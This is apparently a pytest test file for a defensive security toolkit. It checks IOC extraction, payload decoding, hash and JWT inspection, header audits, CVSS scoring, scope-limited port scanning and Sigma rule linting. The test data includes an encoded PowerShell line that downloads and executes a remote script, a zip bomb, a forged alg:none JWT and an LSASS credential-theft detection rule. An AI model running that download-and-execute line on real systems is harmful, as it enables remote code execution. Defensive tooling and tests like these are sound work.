import asyncio
import base64
import gzip
import json
import socket

import pytest

import tools


def test_ioc_extract_and_defang():
    t = "C2 at hxxp://evil[.]example[.]com/a.php and 8.8.8.8, 10.0.0.5 mail bob@corp.io hash " + "a" * 32 + " CVE-2024-3094 T1059.001 file.exe readme.txt"
    r = tools.extract_iocs(t)
    assert "http://evil.example.com/a.php" in r["url"] and "evil.example.com" in r["domain"] and "corp.io" in r["domain"]
    assert r["ipv4"] == ["8.8.8.8", "10.0.0.5"] and {i["ip"]: i["scope"] for i in r["ip_info"]}["10.0.0.5"] == "private"
    assert r["md5"] == ["a" * 32] and r["cve"] == ["CVE-2024-3094"] and r["attack"] == ["T1059.001"]
    assert "file.exe" not in r["domain"] and "readme.txt" not in r["domain"]
    assert tools.defang("http://a.com/x") == "hxxp://a[.]com/x" and tools.refang("hxxps://a[.]com") == "https://a.com"
    assert tools.extract_iocs("999.1.1.1 and 1.2.3")["ipv4"] == []


def test_decode_layers_chain():
    inner = "Invoke-WebRequest http://198.51.100.7/x.ps1 | iex"
    ps = base64.b64encode(inner.encode("utf-16-le")).decode()
    r = tools.decode_layers(f"powershell -NoP -enc {ps}")
    assert r["is_text"] and inner in r["final"] and "198.51.100.7" in r["iocs"]["ipv4"]
    layered = base64.b64encode(gzip.compress(base64.b64encode(b"secret payload text here"))).decode()
    r = tools.decode_layers(layered)
    assert r["layers"] >= 2 and "secret payload text here" in r["final"]
    assert tools.decode_layers("%48%65%6c%6c%6f%20%57%6f%72%6c%64")["final"] == "Hello World"
    assert tools.decode_layers("68656c6c6f20776f726c6421")["final"] == "hello world!"
    assert tools.decode_layers("just normal words")["layers"] == 0


def test_decode_zip_bomb_is_capped():
    import zlib
    bomb = base64.b64encode(zlib.compress(b"A" * (50 * 1024 * 1024))).decode()
    r = tools.decode_layers(bomb)
    assert r["size"] <= tools.MAX_DECODED


def test_convert_roundtrip():
    for m in ("base64", "base64url", "hex", "url", "rot13", "utf16le_b64", "defang"):
        enc = tools.convert(m, "Hello wörld?&=/", decode=False)
        assert tools.convert(m, enc, decode=True) == "Hello wörld?&=/", m
    with pytest.raises(ValueError):
        tools.convert("nope", "x")


def test_hash_tools():
    assert tools.hash_text("abc")["sha256"] == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    names = lambda h: [c["type"] for c in tools.hash_identify(h)["candidates"]]
    assert names("5f4dcc3b5aa765d61d8327deb882cf99")[:2] == ["MD5", "NTLM"]
    assert names("$2b$12$" + "a" * 53) == ["bcrypt"]
    assert names("$krb5tgs$23$*user$REALM$spn*$abcd$ef")[0].startswith("Kerberos 5 TGS")
    assert names("a" * 64)[0] == "SHA-256" and names("a" * 128)[0] == "SHA-512" and names("zzz") == []


def _jwt(h, p, sig="sig"):
    b = lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).decode().rstrip("=")
    return f"{b(h)}.{b(p)}.{sig}"


def test_jwt_flags():
    r = tools.jwt_inspect(_jwt({"alg": "none"}, {"sub": "1"}, ""))
    sev = {i["severity"] for i in r["issues"]}
    assert "critical" in sev and r["verified"] is False
    r = tools.jwt_inspect("Bearer " + _jwt({"alg": "HS256", "kid": "../../x", "jku": "http://a"}, {"exp": 1, "password": "x"}))
    text = " ".join(i["issue"] for i in r["issues"])
    assert "jku" in text and "kid" in text and "expired" in text and "password" in text
    with pytest.raises(ValueError):
        tools.jwt_inspect("not.a.jwt!!")


def test_header_audit_scores():
    bad = "HTTP/1.1 200 OK\nServer: Apache/2.4.49\nSet-Cookie: sid=1\nAccess-Control-Allow-Origin: *\nAccess-Control-Allow-Credentials: true"
    r = tools.audit_headers(bad)
    st = {c["header"]: c["status"] for c in r["checks"]}
    assert st["Strict-Transport-Security"] == "fail" and st["CORS"] == "fail" and st["Cookie sid"] == "fail" and r["grade"] == "F"
    good = ("HTTP/2 200\nStrict-Transport-Security: max-age=63072000; includeSubDomains\nContent-Security-Policy: default-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'\n"
            "X-Content-Type-Options: nosniff\nReferrer-Policy: no-referrer\nPermissions-Policy: camera=()\nSet-Cookie: sid=1; Secure; HttpOnly; SameSite=Lax")
    assert tools.audit_headers(good)["grade"] == "A"
    with pytest.raises(ValueError):
        tools.audit_headers("nothing here")


@pytest.mark.parametrize("vec,score,sev", [
    ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", 9.8, "Critical"),
    ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", 10.0, "Critical"),
    ("CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N", 5.5, "Medium"),
    ("AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N", 5.4, "Medium"),
    ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N", 6.1, "Medium"),
    ("CVSS:3.1/AV:P/AC:H/PR:H/UI:R/S:U/C:N/I:N/A:L", 1.6, "Low"),
    ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N", 0.0, "None"),
])
def test_cvss31(vec, score, sev):
    r = tools.cvss31(vec)
    assert r["score"] == score and r["severity"] == sev


def test_cvss_rejects_bad_vector():
    with pytest.raises(ValueError):
        tools.cvss31("CVSS:3.1/AV:X/AC:L")


def test_scope_and_targets():
    sc = tools.Scope("# in scope\n10.0.0.0/24\n*.corp.example.com\nportal.example.org\n")
    assert sc.check("10.0.0.7")[0] and not sc.check("10.0.1.7")[0]
    assert sc.check("a.corp.example.com")[0] and not sc.check("corp.example.com", resolve=False)[0]
    assert sc.check("portal.example.org", resolve=False)[0] and not sc.check("evil.example.net", resolve=False)[0]
    assert not tools.Scope("").check("10.0.0.1")[0]
    assert tools.expand_targets("10.0.0.0/30") == ["10.0.0.1", "10.0.0.2"]
    with pytest.raises(ValueError):
        tools.expand_targets("10.0.0.0/16")
    assert tools.parse_ports("22, 80,8000-8002") == [22, 80, 8000, 8001, 8002]
    for bad in ("0", "70000", "a-b", "1-5000"):
        with pytest.raises(ValueError):
            tools.parse_ports(bad)
    assert tools.cidr_info("192.168.1.0/24")["addresses"] == 256


def test_tcp_scan_scope_enforced():
    async def run():
        srv = await asyncio.start_server(lambda r, w: (w.write(b"SSH-2.0-TestBanner\r\n"), w.close()), "127.0.0.1", 0)
        port = srv.sockets[0].getsockname()[1]
        try:
            ok = await tools.tcp_scan(["127.0.0.1"], [port, 1], tools.Scope("127.0.0.0/8"))
            blocked = await tools.tcp_scan(["127.0.0.1"], [port], tools.Scope("10.0.0.0/8"))
            empty = await tools.tcp_scan(["127.0.0.1"], [port], tools.Scope(""))
        finally:
            srv.close()
        return port, ok, blocked, empty
    port, ok, blocked, empty = asyncio.run(run())
    assert [o["port"] for o in ok["open"]] == [port] and "TestBanner" in ok["open"][0]["banner"]
    assert blocked["open"] == [] and blocked["skipped"][0]["reason"].startswith("IP is outside")
    assert empty["open"] == [] and "empty" in empty["skipped"][0]["reason"]


RULE = """title: Suspicious LSASS access
id: 0f4c7a9e-1b6d-4f4e-9a55-0d4a1e0b9c11
status: experimental
logsource: {category: process_access, product: windows}
detection:
  selection:
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess|contains: '0x1010'
  filter:
    SourceImage|startswith: 'C:\\Windows\\System32\\'
  condition: selection and not filter
falsepositives: [EDR agents]
level: high
tags: [attack.credential-access, attack.t1003.001]
"""


def test_sigma_lint():
    ok = tools.lint_sigma(RULE, ["T1003.001"])
    assert ok["valid"] and ok["techniques"] == ["T1003.001"]
    bad = tools.lint_sigma(RULE.replace("selection and not filter", "selection and missing").replace("|endswith", "|endswithh").replace("high", "severe"), ["T1003.001"])
    msgs = " ".join(i["message"] for i in bad["issues"])
    assert not bad["valid"] and "undefined selection 'missing'" in msgs and "endswithh" in msgs and "Invalid level" in msgs
    assert not tools.lint_sigma("title: x\n  bad: [", [])["valid"]
    assert "not in the bundled" in " ".join(i["message"] for i in tools.lint_sigma(RULE.replace("t1003.001", "t9999.001"), ["T1003.001"])["issues"])
